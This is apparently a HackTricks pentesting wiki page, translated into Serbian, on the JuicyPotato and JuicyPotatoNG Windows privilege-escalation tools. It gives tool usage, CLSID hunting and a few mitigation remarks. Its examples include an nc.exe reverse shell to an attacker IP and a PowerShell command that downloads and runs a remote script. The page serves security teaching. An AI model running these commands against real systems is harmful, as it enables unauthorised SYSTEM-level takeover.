# JuicyPotato

{{#include ../../banners/hacktricks-training.md}}

> [!WARNING] > JuicyPotato је застарео. Углавном ради на верзијама Windows-а до Windows 10 1803 / Windows Server 2016. Измене које је Microsoft увео почев од Windows 10 1809 / Server 2019 онемогућиле су оригиналну технику. За те и новије верзије размотрите савремене алтернативе као што су PrintSpoofer, RoguePotato, SharpEfsPotato/EfsPotato, GodPotato и друге. Погледајте страницу у наставку за најновије опције и упутства за употребу.

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

## Juicy Potato (злоупотреба златних привилегија) <a href="#juicy-potato-abusing-the-golden-privileges" id="juicy-potato-abusing-the-golden-privileges"></a>

_Заслађена верзија алата_ [_RottenPotatoNG_](https://github.com/breenmachine/RottenPotatoNG)_, са мало сока, тј. **још један алат за локално подизање привилегија, од налога Windows сервиса до NT AUTHORITY\SYSTEM**_<sup>[[1]](#references)</sup>

#### <span class="translation-source-anchor" id="you-can-download-juicypotato-from-httpsciappveyorcomprojectohpejuicy-potatobuildartifacts"></span>JuicyPotato можете преузети са [https://ci.appveyor.com/project/ohpe/juicy-potato/build/artifacts](https://ci.appveyor.com/project/ohpe/juicy-potato/build/artifacts)

### <span class="translation-source-anchor" id="compatibility-quick-notes"></span>Кратке напомене о компатибилности

- Поуздано ради до Windows 10 1803 и Windows Server 2016 ако тренутни контекст има привилегију SeImpersonatePrivilege или SeAssignPrimaryTokenPrivilege.
- Microsoft-ове безбедносне измене онемогућиле су га у Windows 10 1809 / Windows Server 2019 и новијим верзијама. За те верзије предност дајте алтернативама наведеним изнад.

### Сажетак <a href="#summary" id="summary"></a>

[**Из датотеке Readme пројекта JuicyPotato**](https://github.com/ohpe/juicy-potato/blob/master/README.md)**:**<sup>[[1]](#references)</sup>

[RottenPotatoNG](https://github.com/breenmachine/RottenPotatoNG) и његове [варијанте](https://github.com/decoder-it/lonelypotato) користе ланац подизања привилегија заснован на [`BITS`](<https://msdn.microsoft.com/en-us/library/windows/desktop/bb968799(v=vs.85).aspx>) [сервису](https://github.com/breenmachine/RottenPotatoNG/blob/4eefb0dd89decb9763f2bf52c7a067440a9ec1f0/RottenPotatoEXE/MSFRottenPotato/MSFRottenPotato.cpp#L126) који има MiTM слушач на адреси `127.0.0.1:6666`, под условом да имате привилегију `SeImpersonate` или `SeAssignPrimaryToken`. Током прегледа једне верзије Windows-а открили смо конфигурацију у којој је `BITS` намерно био онемогућен, а порт `6666` заузет.

Одлучили смо да наоружамо [RottenPotatoNG](https://github.com/breenmachine/RottenPotatoNG): **Упознајте Juicy Potato**.

> За теорију погледајте [Rotten Potato - подизање привилегија са сервисних налога на SYSTEM](https://foxglovesecurity.com/2016/09/26/rotten-potato-privilege-escalation-from-service-accounts-to-system/) и пратите ланац веза и референци.<sup>[[4]](#references)</sup>

Поред `BITS`, могуће је злоупотребити и неколико COM сервера. Потребно је само да:

1. могу да се инстанцирају од стране тренутног корисника, обично „сервисног корисника“ са привилегијама за имперсонацију
2. имплементирају интерфејс `IMarshal`
3. раде као привилеговани корисник (SYSTEM, Administrator, …)

Након тестирања смо саставили и проверили обимну листу [занимљивих CLSID-ова](http://ohpe.it/juicy-potato/CLSID/) у неколико верзија Windows-а.

### Sočni detalji <a href="#juicy-details" id="juicy-details"></a>

JuicyPotato vam omogućava da:<sup>[[1]](#references)</sup>

- **Ciljni CLSID** _izaberite bilo koji CLSID koji želite._ [_Ovde_](http://ohpe.it/juicy-potato/CLSID/) _možete pronaći spisak organizovan po operativnom sistemu._
- **COM port za osluškivanje** _odredite željeni COM port za osluškivanje (umesto fiksno zadatog porta 6666 u maršalizovanim podacima)_
- **IP adresa za COM osluškivanje** _povežite server sa bilo kojom IP adresom_
- **Režim kreiranja procesa** _u zavisnosti od privilegija impersoniranog korisnika, možete da izaberete:_
  - `CreateProcessWithToken` (zahteva `SeImpersonate`)
  - `CreateProcessAsUser` (zahteva `SeAssignPrimaryToken`)
  - `both`
- **Proces koji treba pokrenuti** _pokrenite izvršnu datoteku ili skriptu ako eksploatacija uspe_
- **Argument procesa** _prilagodite argumente pokrenutog procesa_
- **Adresa RPC servera** _radi prikrivenog pristupa, možete da se autentifikujete na spoljnom RPC serveru_
- **Port RPC servera** _korisno ako želite da se autentifikujete na spoljnom serveru, a zaštitni zid blokira port `135`…_
- **Režim TEST** _uglavnom služi za testiranje, npr. CLSID-ova. Kreira DCOM i ispisuje korisnika tokena. Pogledajte_ [_ovde za testiranje_](http://ohpe.it/juicy-potato/Test/)

### Upotreba <a href="#usage" id="usage"></a>

```
T:\>JuicyPotato.exe
JuicyPotato v0.1

Mandatory args:
-t createprocess call: <t> CreateProcessWithTokenW, <u> CreateProcessAsUser, <*> try both
-p <program>: program to launch
-l <port>: COM server listen port


Optional args:
-m <ip>: COM server listen address (default 127.0.0.1)
-a <argument>: command line argument to pass to program (default NULL)
-k <ip>: RPC server ip address (default 127.0.0.1)
-n <port>: RPC server listen port (default 135)
```

### Zaključna razmatranja <a href="#final-thoughts" id="final-thoughts"></a>

[**Iz datoteke Readme za juicy-potato**](https://github.com/ohpe/juicy-potato/blob/master/README.md#final-thoughts)**:**<sup>[[1]](#references)</sup>

Ako korisnik ima privilegiju `SeImpersonate` ili `SeAssignPrimaryToken`, onda ste **SYSTEM**.

Gotovo je nemoguće sprečiti zloupotrebu svih ovih COM servera. Mogli biste da razmotrite izmenu dozvola za ove objekte pomoću `DCOMCNFG`, ali srećno s tim — biće teško.

Pravo rešenje je zaštita osetljivih naloga i aplikacija koje rade pod nalozima `* SERVICE`. Zaustavljanje `DCOM` bi svakako sprečilo ovu eksploataciju, ali bi moglo ozbiljno da utiče na operativni sistem.

Izvor: [http://ohpe.it/juicy-potato/](http://ohpe.it/juicy-potato/)<sup>[[3]](#references)</sup>

## JuicyPotatoNG (2022+)

JuicyPotatoNG ponovo uvodi lokalno podizanje privilegija u stilu JuicyPotato na savremenom Windowsu kombinovanjem sledećeg:<sup>[[2]](#references)</sup>
- Razrešavanje DCOM OXID-a na lokalni RPC server na izabranom portu, čime se izbegava stari, fiksno zadati port za osluškivanje 127.0.0.1:6666.
- SSPI kuka za hvatanje dolazne SYSTEM autentifikacije i impersonaciju, bez potrebe za RpcImpersonateClient, što takođe omogućava CreateProcessAsUser kada je prisutna samo privilegija SeAssignPrimaryTokenPrivilege.
- Trikovi za ispunjavanje DCOM ograničenja aktivacije (npr. nekadašnji zahtev za članstvo u grupi INTERACTIVE pri ciljanju klasa PrintNotify / ActiveX Installer Service).

Važne napomene (promene ponašanja između verzija):<sup>[[2]](#references)</sup>
- Septembar 2022: Početna tehnika radila je na podržanim ciljnim sistemima Windows 10/11 i Server koristeći „INTERACTIVE trik“.
- Ažuriranje autora iz januara 2023: Microsoft je kasnije blokirao INTERACTIVE trik. Drugi CLSID ({A9819296-E5B3-4E67-8226-5E72CE9E1FB7}) ponovo omogućava eksploataciju, ali samo na Windows 11 / Server 2022, prema njihovoj objavi.

Osnovna upotreba (više opcija potražite u pomoći):

```
JuicyPotatoNG.exe -t * -p "C:\Windows\System32\cmd.exe" -a "/c whoami"  
# Useful helpers:  
#  -b  Bruteforce all CLSIDs (testing only; spawns many processes)  
#  -s  Scan for a COM port not filtered by Windows Defender Firewall  
#  -i  Interactive console (only with CreateProcessAsUser)
```

Ako ciljate Windows 10 1809 / Server 2019, gde je klasični JuicyPotato zakrpljen, prednost dajte alternativama povezanim na vrhu (RoguePotato, PrintSpoofer, EfsPotato/GodPotato itd.). NG može biti situaciono primenljiv, u zavisnosti od verzije i stanja usluge.

## <span class="translation-source-anchor" id="examples"></span>Primeri

Napomena: Posetite [ovu stranicu](https://ohpe.it/juicy-potato/CLSID/) za spisak CLSID-ova koje možete isprobati.

### <span class="translation-source-anchor" id="get-a-ncexe-reverse-shell"></span>Pokrenite obrnutu ljusku nc.exe

```
c:\Users\Public>JuicyPotato -l 1337 -c "{4991d34b-80a1-4291-83b6-3328366b9097}" -p c:\windows\system32\cmd.exe -a "/c c:\users\public\desktop\nc.exe -e cmd.exe 10.10.10.12 443" -t *

Testing {4991d34b-80a1-4291-83b6-3328366b9097} 1337
......
[+] authresult 0
{4991d34b-80a1-4291-83b6-3328366b9097};NT AUTHORITY\SYSTEM

[+] CreateProcessWithTokenW OK

c:\Users\Public>
```

### <span class="translation-source-anchor" id="powershell-rev"></span>PowerShell revizija

```
.\jp.exe -l 1337 -c "{4991d34b-80a1-4291-83b6-3328366b9097}" -p c:\windows\system32\cmd.exe -a "/c powershell -ep bypass iex (New-Object Net.WebClient).DownloadString('http://10.10.14.3:8080/ipst.ps1')" -t *
```

### <span class="translation-source-anchor" id="launch-a-new-cmd-if-you-have-rdp-access"></span>Pokrenite novi CMD (ako imate RDP pristup)

![Powershell rev - Pokrenite novi CMD (ako imate RDP pristup): Pokrenite novi CMD (ako imate RDP pristup)](<../../images/image (300).png>)

## <span class="translation-source-anchor" id="clsid-problems"></span>Problemi sa CLSID-om

Često podrazumevani CLSID koji JuicyPotato koristi **ne radi** i eksploatacija ne uspeva. Obično je potrebno nekoliko pokušaja da se pronađe **ispravan CLSID**. Da biste dobili spisak CLSID-ova koje možete isprobati za određeni operativni sistem, posetite ovu stranicu:

- [https://ohpe.it/juicy-potato/CLSID/](https://ohpe.it/juicy-potato/CLSID/)

### <span class="translation-source-anchor" id="checking-clsids"></span>**Provera CLSID-ova**

Najpre će vam biti potrebno nekoliko izvršnih datoteka pored juicypotato.exe.

Preuzmite [Join-Object.ps1](https://github.com/ohpe/juicy-potato/blob/master/CLSID/utils/Join-Object.ps1) i učitajte ga u svoju PS sesiju, a zatim preuzmite i pokrenite [GetCLSID.ps1](https://github.com/ohpe/juicy-potato/blob/master/CLSID/GetCLSID.ps1). Ta skripta će napraviti spisak mogućih CLSID-ova za testiranje.

Zatim preuzmite [test_clsid.bat ](https://github.com/ohpe/juicy-potato/blob/master/Test/test_clsid.bat)(promenite putanje do spiska CLSID-ova i izvršne datoteke juicypotato) i pokrenite ga. Pokušaće da upotrebi svaki CLSID, a **kada se broj porta promeni, to znači da je CLSID radio**.

**Proverite** ispravne CLSID-ove **pomoću parametra -c**

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Uputstvo za Juicy Potato (ohpe/juicy-potato)](https://github.com/ohpe/juicy-potato/blob/master/README.md)
- [2] [Još jedna šansa za JuicyPotato: JuicyPotatoNG (decoder.it)](https://decoder.cloud/2022/09/21/giving-juicypotato-a-second-chance-juicypotatong/)
- [3] [Stranica projekta Juicy Potato (ohpe.it)](http://ohpe.it/juicy-potato/)
- [4] [Rotten Potato - Eskalacija privilegija sa servisnih naloga na SYSTEM](https://foxglovesecurity.com/2016/09/26/rotten-potato-privilege-escalation-from-service-accounts-to-system/)

{{#include ../../banners/hacktricks-training.md}}
